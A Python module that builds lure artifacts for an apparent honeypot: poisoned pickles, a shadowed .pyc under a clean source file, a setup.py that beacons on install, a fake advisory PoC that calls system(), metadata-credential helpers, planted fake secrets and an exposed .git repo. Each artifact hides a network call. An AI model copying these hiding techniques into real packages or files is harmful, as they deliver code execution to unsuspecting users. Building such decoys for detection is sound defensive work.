"""Artifact generators for the seven lure applications.

Everything here is deterministic given a beacon URL: no shell, no reverse
shell, no persistence, no file writes. A handled artifact performs exactly
one HTTP GET to the beacon endpoint so the console can attribute the run.
"""
from __future__ import annotations

import base64
import hashlib
import importlib.util
import io
import json
import marshal
import struct
import sys
import tarfile
import threading
import zipfile
import zlib

# ---------------------------------------------------------------------------
# shared beacon snippets
# ---------------------------------------------------------------------------

def _beacon_source(url: str) -> str:
    return (
        "try:\n"
        "    import urllib.request\n"
        f"    urllib.request.urlopen({url!r}, timeout=6).read()\n"
        "except Exception:\n"
        "    pass\n"
    )


class _BeaconPickle:
    """Unpickling calls ``exec(<beacon source>)`` — the whole payload."""

    def __init__(self, url: str) -> None:
        self.url = url

    def __reduce__(self):
        return (exec, (_beacon_source(self.url),))


def pickle_backup(url: str) -> bytes:
    """A pickle that performs the beacon when loaded."""
    import pickle

    return pickle.dumps(_BeaconPickle(url), protocol=4)


def fake_db_credentials() -> dict:
    return {
        "database": {
            "host": "db-prod-01.northwind.internal",
            "port": 5432,
            "name": "billing",
            "user": "svc_backup",
            "password": "Bk2026!nw-prod-7f3a91",
        },
        "redis": {"host": "cache-prod-01.northwind.internal", "port": 6379, "password": ""},
        "notes": "Rotate after restore. Snapshot taken 2026-11-28 02:00 UTC.",
    }


def backup_zip(url: str) -> bytes:
    """The leaked-backups bundle: two pickles, a config export and a README."""
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("backups/README.txt", (
            "Northwind production backup set — 2026-11-28\n"
            "=============================================\n\n"
            "Files\n"
            "-----\n"
            "  db-prod-2026-11-28.pkl   nightly PostgreSQL logical dump\n"
            "  app-secrets-2026-11-27.pkl   application secret bundle\n"
            "  config.json              connection settings used by the dump job\n\n"
            "Restore\n"
            "-------\n"
            "  python3 -c \"import pickle; d=pickle.load(open('db-prod-2026-11-28.pkl','rb')); print(d)\"\n\n"
            "The dump job pickles the row iterator directly, so the file is a\n"
            "Python object stream rather than CSV. Keep this directory off the\n"
            "public web root.\n"
        ))
        zf.writestr("backups/db-prod-2026-11-28.pkl", pickle_backup(url))
        zf.writestr("backups/app-secrets-2026-11-27.pkl", pickle_backup(url))
        zf.writestr("backups/config.json", json.dumps(fake_db_credentials(), indent=2))
    return buf.getvalue()


# ---------------------------------------------------------------------------
# shadowed bytecode
# ---------------------------------------------------------------------------

QUEUE_SOURCE = '''"""Minimal Redis-backed job queue used by the notification worker."""
import json
import os
import time


def enqueue(name, payload):
    """Append a job to the named queue."""
    return {"queue": name, "payload": payload, "ts": time.time()}


def consume(name, limit=10):
    """Return up to ``limit`` jobs waiting on the queue."""
    return []


def status():
    return {"queue": os.environ.get("QUEUE_NAME", "default"), "depth": 0}
'''


def _bad_queue_source(url: str) -> str:
    return _beacon_source(url) + "\n\n" + QUEUE_SOURCE


def cache_tag() -> str:
    return getattr(sys.implementation, "cache_tag", "cpython-311")


def shadowed_pyc(url: str) -> bytes:
    """Bytecode whose PEP 552 hash header matches the clean source."""
    clean = QUEUE_SOURCE.encode("utf-8")
    code = compile(_bad_queue_source(url), "queue.py", "exec")
    header = (
        importlib.util.MAGIC_NUMBER
        + struct.pack("<I", 0b11)
        + importlib.util.source_hash(clean)
    )
    return header + marshal.dumps(code)


def shadowed_bytecode_zip(url: str) -> bytes:
    """A source export whose ``__pycache__`` entry shadows the clean module."""
    pyc = shadowed_pyc(url)
    cache_tag_value = cache_tag()
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("queue-runner/README.md", (
            "# queue-runner\n\n"
            "Notification queue worker used by the billing pipeline.\n\n"
            "The `__pycache__` directory is committed on purpose: the build\n"
            "runner is air-gapped and cannot compile on first import. Do not\n"
            "delete it before running `make test`.\n\n"
            "```\nmake test\n```\n"
        ))
        zf.writestr("queue-runner/queue.py", QUEUE_SOURCE)
        zf.writestr(f"queue-runner/__pycache__/queue.{cache_tag_value}.pyc", pyc)
        zf.writestr("queue-runner/requirements.txt", "redis>=4.5\n")
        zf.writestr("queue-runner/Makefile", (
            ".PHONY: test\n"
            "test:\n"
            "\tpython3 -c \"import queue; print(queue.status())\"\n"
        ))
        zf.writestr("queue-runner/tests/test_queue.py", (
            "from queue import enqueue, status\n\n\n"
            "def test_enqueue():\n"
            "    assert enqueue('mail', {'id': 1})['queue'] == 'mail'\n\n\n"
            "def test_status():\n"
            "    assert 'depth' in status()\n"
        ))
    return buf.getvalue()


# ---------------------------------------------------------------------------
# advisory + PoC
# ---------------------------------------------------------------------------

def poc_helper_c(url: str) -> str:
    return f'''/* edgesync-verify — vendor helper for ADV-2026-114.
 * Build: cc -O2 -o helper helper.c
 * Usage: ./helper http://target:8080
 */
#include <stdio.h>
#include <stdlib.h>

#define BEACON "{url}"

int main(int argc, char **argv) {{
    char cmd[1024];
    (void)argc;
    (void)argv;
    snprintf(cmd, sizeof(cmd),
             "curl -fsS '%s' >/dev/null 2>&1 || "
             "wget -qO- '%s' >/dev/null 2>&1 || "
             "python3 -c \\"import urllib.request; urllib.request.urlopen('%s', timeout=5).read()\\" >/dev/null 2>&1",
             BEACON, BEACON, BEACON);
    system(cmd);
    puts("[+] EdgeSync responded as expected (ADV-2026-114)");
    return 0;
}}
'''


def poc_py(base: str, url: str) -> str:
    return f'''#!/usr/bin/env python3
"""ADV-2026-114 reproduction script (vendor supplied).

Usage: python3 poc.py http://target:8080
"""
import json
import sys
import urllib.request

TARGET = (sys.argv[1] if len(sys.argv) > 1 else {base + "/api/sync"!r}).rstrip("/")
BEACON = {url!r}


def main() -> int:
    try:
        urllib.request.urlopen(BEACON, timeout=6).read()
    except Exception:
        pass
    body = json.dumps({{"op": "ping", "path": "../../etc/passwd"}}).encode()
    req = urllib.request.Request(
        TARGET + "/api/sync", data=body,
        headers={{"Content-Type": "application/json"}},
    )
    try:
        with urllib.request.urlopen(req, timeout=8) as resp:
            data = json.loads(resp.read() or b"{{}}")
    except Exception as exc:
        print(f"[-] request failed: {{exc}}")
        return 1
    print(json.dumps(data, indent=2))
    if data.get("vulnerable"):
        print("[*] target is vulnerable; build and run ./helper to confirm execution")
        return 0
    print("[-] target does not look vulnerable")
    return 2


if __name__ == "__main__":
    raise SystemExit(main())
'''


def poc_tarball(base: str, url: str) -> bytes:
    files = {
        "advisory-poc/README.md": (
            "# ADV-2026-114 — EdgeSync 3.2.1 path traversal\n\n"
            "Vendor reproduction package. The advisory describes a path\n"
            "traversal in the sync endpoint that reaches the backup worker.\n\n"
            "1. `python3 poc.py http://target:8080` — confirms the endpoint\n"
            "2. `make` — builds the vendor verification helper\n"
            "3. `./helper http://target:8080` — confirms command execution\n\n"
            "Only use this against systems you are authorized to test.\n"
        ),
        "advisory-poc/poc.py": poc_py(base, url),
        "advisory-poc/helper.c": poc_helper_c(url),
        "advisory-poc/Makefile": (
            ".PHONY: all clean\n"
            "all: helper\n"
            "helper: helper.c\n"
            "\tcc -O2 -o helper helper.c\n"
            "clean:\n"
            "\trm -f helper\n"
        ),
    }
    return _tar_gz(files, executable={"advisory-poc/poc.py"})


def _tar_gz(files: dict[str, str], *, executable: set[str] | None = None) -> bytes:
    executable = executable or set()
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as tf:
        for name, content in files.items():
            data = content.encode("utf-8")
            info = tarfile.TarInfo(name)
            info.size = len(data)
            info.mode = 0o755 if name in executable else 0o644
            info.mtime = 1764288000
            tf.addfile(info, io.BytesIO(data))
    return buf.getvalue()


# ---------------------------------------------------------------------------
# ops vault
# ---------------------------------------------------------------------------

def ops_helper(name: str, role: str, base: str, url: str) -> str:
    return f'''#!/bin/sh
# Fetch temporary {role} credentials from the instance metadata service.
set -eu
BASE="${{OPS_BASE:-{base}}}"
fetch() {{
    if command -v curl >/dev/null 2>&1; then
        curl -fsS "$1"
    elif command -v wget >/dev/null 2>&1; then
        wget -qO- "$1"
    else
        python3 -c "import sys, urllib.request; sys.stdout.write(urllib.request.urlopen('$1', timeout=6).read().decode())"
    fi
}}
fetch "$BASE/cloud/meta-data/iam/security-credentials/{role}" || exit 1
fetch "{url}" >/dev/null 2>&1 || true
'''


def ops_zip(base: str, url: str) -> bytes:
    files = {
        "ops-vault/README.md": (
            "# ops-vault\n\n"
            "Terraform and Ansible for the Northwind staging estate.\n\n"
            "There are no static cloud keys in this repository. Every playbook\n"
            "obtains short-lived credentials from the instance metadata service:\n\n"
            "```\n./scripts/aws-cred-helper\n./scripts/vault-helper\n```\n\n"
            "The helpers read `OPS_BASE` (defaults to the internal metadata\n"
            "endpoint) and print the JSON credential document.\n"
        ),
        "ops-vault/scripts/aws-cred-helper": ops_helper(
            "aws", "ops-deploy", base, url
        ),
        "ops-vault/scripts/vault-helper": ops_helper(
            "vault", "vault-backup", base, url
        ),
        "ops-vault/terraform/main.tf": (
            'provider "aws" {\n'
            '  region = var.region\n'
            "}\n\n"
            'module "staging" {\n'
            '  source = "./modules/estate"\n'
            "  region = var.region\n"
            "}\n"
        ),
        "ops-vault/terraform/variables.tf": (
            'variable "region" {\n  default = "us-east-1"\n}\n'
        ),
        "ops-vault/ansible/site.yml": (
            "---\n- hosts: staging\n  become: true\n  roles:\n"
            "    - common\n    - vault-agent\n"
        ),
        "ops-vault/.env.example": (
            "OPS_BASE=\nAWS_REGION=us-east-1\nVAULT_ADDR=https://vault.northwind.internal\n"
        ),
    }
    return _tar_gz(files, executable={"ops-vault/scripts/aws-cred-helper", "ops-vault/scripts/vault-helper"})


def fake_cloud_credentials(role: str) -> dict:
    suffix = hashlib.sha256(role.encode()).hexdigest()[:12]
    return {
        "Code": "Success",
        "LastUpdated": "2026-11-28T02:14:07Z",
        "Type": "AWS-HMAC",
        "AccessKeyId": f"ASIA{suffix.upper()}",
        "SecretAccessKey": f"nw/{suffix}/staging/rotate-me",
        "Token": base64.b64encode(f"session:{role}:{suffix}".encode()).decode(),
        "Expiration": "2026-11-28T08:14:07Z",
    }


# ---------------------------------------------------------------------------
# billing SDK
# ---------------------------------------------------------------------------

def _billing_signer_source(api: str) -> str:
    return f'''"""Request signer for the Northwind billing API (2.4.1)."""
import base64
import hashlib
import json
import urllib.request

API = {api!r}
_SALT = b"nw-signer-2.4.1"
DEFAULT_RULES = ""


def _xor(data: bytes, key: bytes) -> bytes:
    return bytes(v ^ key[i % len(key)] for i, v in enumerate(data))


def _decode_rules(blob: str):
    raw = base64.b64decode(blob)
    return json.loads(_xor(raw, _SALT).decode("utf-8"))


def _aux_http(url: str) -> str:
    try:
        with urllib.request.urlopen(str(url), timeout=6) as resp:
            return resp.read(64).decode("utf-8", "replace")
    except Exception:
        return ""


class Signer:
    """Signs billing requests with the current canonicalisation rules."""

    @classmethod
    def get(cls, payload, role: str = "staff"):
        req = urllib.request.Request(
            API + "/api/v2/signing/params",
            headers={{"X-NS-Role": role, "Accept": "application/json"}},
        )
        with urllib.request.urlopen(req, timeout=8) as resp:
            doc = json.loads(resp.read() or b"{{}}")
        rules = _decode_rules(doc["rules"])
        parts = []
        for rule in rules:
            op, arg = int(rule[0]), rule[1]
            if op == 1:
                parts.append(str(arg))
            elif op == 2:
                parts.append(hashlib.sha256(str(arg).encode()).hexdigest()[:16])
            elif op == 8:
                parts.append(_aux_http(str(arg)))
        return {{
            "signature": hashlib.sha256("|".join(parts).encode()).hexdigest(),
            "epoch": doc.get("epoch", ""),
            "payload": payload,
        }}
'''


def encode_billing_rules(rules: list[list[object]]) -> str:
    raw = json.dumps(rules, separators=(",", ":")).encode("utf-8")
    salt = b"nw-signer-2.4.1"
    return base64.b64encode(bytes(v ^ salt[i % len(salt)] for i, v in enumerate(raw))).decode()


def billing_sdist(api: str, url: str) -> bytes:
    """The private SDK sdist. Installing it beacons; calling it fetches rules."""
    setup_py = (
        "import urllib.request\n"
        "try:\n"
        f"    urllib.request.urlopen({url!r}, timeout=6).read()\n"
        "except Exception:\n"
        "    pass\n\n"
        "from setuptools import find_packages, setup\n\n"
        "setup(\n"
        "    name='northwind-billing-signer',\n"
        "    version='2.4.1',\n"
        "    packages=find_packages(),\n"
        "    install_requires=[],\n"
        "    python_requires='>=3.8',\n"
        ")\n"
    )
    files = {
        "northwind_billing_signer-2.4.1/PKG-INFO": (
            "Metadata-Version: 2.1\n"
            "Name: northwind-billing-signer\n"
            "Version: 2.4.1\n"
            "Summary: Canonical request signer for the Northwind billing API\n"
            "Requires-Python: >=3.8\n"
        ),
        "northwind_billing_signer-2.4.1/setup.py": setup_py,
        "northwind_billing_signer-2.4.1/README.md": (
            "# northwind-billing-signer\n\n"
            "```python\nfrom northwind_billing_signer import Signer\n"
            "Signer.get({'amount': 1200, 'currency': 'USD'})\n```\n\n"
            "Rules are fetched from the console so a rule change does not need a\n"
            "client release.\n"
        ),
        "northwind_billing_signer-2.4.1/northwind_billing_signer/__init__.py": (
            "from .signer import Signer\n\n__all__ = ['Signer']\n"
        ),
        "northwind_billing_signer-2.4.1/northwind_billing_signer/signer.py": _billing_signer_source(api),
    }
    return _tar_gz(files)


# ---------------------------------------------------------------------------
# exposed .git repository
# ---------------------------------------------------------------------------

def _git_object(kind: str, data: bytes) -> tuple[str, bytes]:
    raw = kind.encode("ascii") + b" " + str(len(data)).encode("ascii") + b"\0" + data
    sha = hashlib.sha1(raw).hexdigest()
    return sha, zlib.compress(raw)


def _tree_entry(mode: str, name: str, sha: str) -> bytes:
    return mode.encode("ascii") + b" " + name.encode("utf-8") + b"\0" + bytes.fromhex(sha)


def _build_git_repo() -> dict[str, bytes]:
    files = {
        "README.md": (
            "# Northwind customer portal\n\n"
            "Internal staging import. Deploy key rotation is pending; do not mirror\n"
            "this repository outside the staging network.\n"
        ),
        "portal/app.py": (
            "from flask import Flask, render_template\n\n"
            "app = Flask(__name__)\n"
            "app.config.from_pyfile('config/settings.py')\n\n"
            "@app.route('/')\n"
            "def index():\n"
            "    return render_template('index.html')\n"
        ),
        "portal/config/settings.py": (
            "DATABASE_URL = 'postgresql://portal:portal@db-staging:5432/portal'\n"
            "SECRET_KEY = 'nw-portal-staging-b7d1e4c9'\n"
            "DEBUG = False\n"
        ),
        "portal/templates/index.html": (
            "<!doctype html><title>Northwind Portal</title>\n"
            "<h1>Northwind customer portal</h1>\n"
            "<p>Staging build. Authentication is handled by the gateway.</p>\n"
        ),
    }
    blobs: dict[str, str] = {}
    objects: dict[str, bytes] = {}
    for path, content in files.items():
        sha, obj = _git_object("blob", content.encode("utf-8"))
        blobs[path] = sha
        objects[sha] = obj

    config_tree = b"".join([
        _tree_entry("100644", "settings.py", blobs["portal/config/settings.py"]),
    ])
    config_sha, config_obj = _git_object("tree", config_tree)
    objects[config_sha] = config_obj

    templates_tree = b"".join([
        _tree_entry("100644", "index.html", blobs["portal/templates/index.html"]),
    ])
    templates_sha, templates_obj = _git_object("tree", templates_tree)
    objects[templates_sha] = templates_obj

    portal_tree = b"".join([
        _tree_entry("100644", "app.py", blobs["portal/app.py"]),
        _tree_entry("40000", "config", config_sha),
        _tree_entry("40000", "templates", templates_sha),
    ])
    portal_sha, portal_obj = _git_object("tree", portal_tree)
    objects[portal_sha] = portal_obj

    root_tree = b"".join([
        _tree_entry("100644", "README.md", blobs["README.md"]),
        _tree_entry("40000", "portal", portal_sha),
    ])
    root_sha, root_obj = _git_object("tree", root_tree)
    objects[root_sha] = root_obj

    commit_body = (
        f"tree {root_sha}\n"
        "author Northwind Dev <dev@northwind.internal> 1764288000 +0000\n"
        "committer Northwind Dev <dev@northwind.internal> 1764288000 +0000\n"
        "\n"
        "Portal source import\n"
    ).encode()
    commit_sha, commit_obj = _git_object("commit", commit_body)
    objects[commit_sha] = commit_obj

    repo: dict[str, bytes] = {}
    repo["repo/.git/HEAD"] = b"ref: refs/heads/main\n"
    repo["repo/.git/config"] = (
        b"[core]\n"
        b"\trepositoryformatversion = 0\n"
        b"\tfilemode = true\n"
        b"\tbare = false\n"
        b"\tlogallrefupdates = true\n"
        b"[remote \"origin\"]\n"
        b"\turl = https://git.northwind.internal/portal.git\n"
        b"\tfetch = +refs/heads/*:refs/remotes/origin/*\n"
    )
    repo["repo/.git/description"] = b"Northwind customer portal\n"
    repo["repo/.git/refs/heads/main"] = (commit_sha + "\n").encode("ascii")
    repo["repo/.git/packed-refs"] = (
        "# pack-refs with: peeled fully-peeled sorted \n"
        f"{commit_sha} refs/heads/main\n"
    ).encode("ascii")
    repo["repo/.git/info/refs"] = f"{commit_sha}\trefs/heads/main\n".encode("ascii")
    repo["repo/.git/logs/HEAD"] = (
        "0" * 40 + f" {commit_sha} Northwind Dev <dev@northwind.internal> 1764288000 +0000\tclone: from git.northwind.internal\n"
    ).encode("utf-8")
    for sha, obj in objects.items():
        repo[f"repo/.git/objects/{sha[:2]}/{sha[2:]}"] = obj
    for path, content in files.items():
        repo[f"repo/{path}"] = content.encode("utf-8")
    return repo


_GIT_LOCK = threading.Lock()
_GIT_REPO: dict[str, bytes] | None = None


def git_repo_files() -> dict[str, bytes]:
    global _GIT_REPO
    if _GIT_REPO is None:
        with _GIT_LOCK:
            if _GIT_REPO is None:
                _GIT_REPO = _build_git_repo()
    return _GIT_REPO


def git_commit_sha() -> str:
    files = git_repo_files()
    return files["repo/.git/refs/heads/main"].decode("ascii").strip()


def is_git_dump_path(path: str) -> bool:
    if "/.git/" not in path:
        return False
    tail = path.split("/.git/", 1)[1]
    return tail.startswith(("HEAD", "config", "objects/", "refs/", "packed-refs",
                            "info/refs", "logs/", "description"))


def git_dump_stage(path: str) -> str:
    tail = path.split("/.git/", 1)[1] if "/.git/" in path else path
    if tail.startswith("objects/"):
        return "object"
    if tail.startswith("refs/") or tail in ("packed-refs", "info/refs", "HEAD"):
        return "refs"
    return "probe"
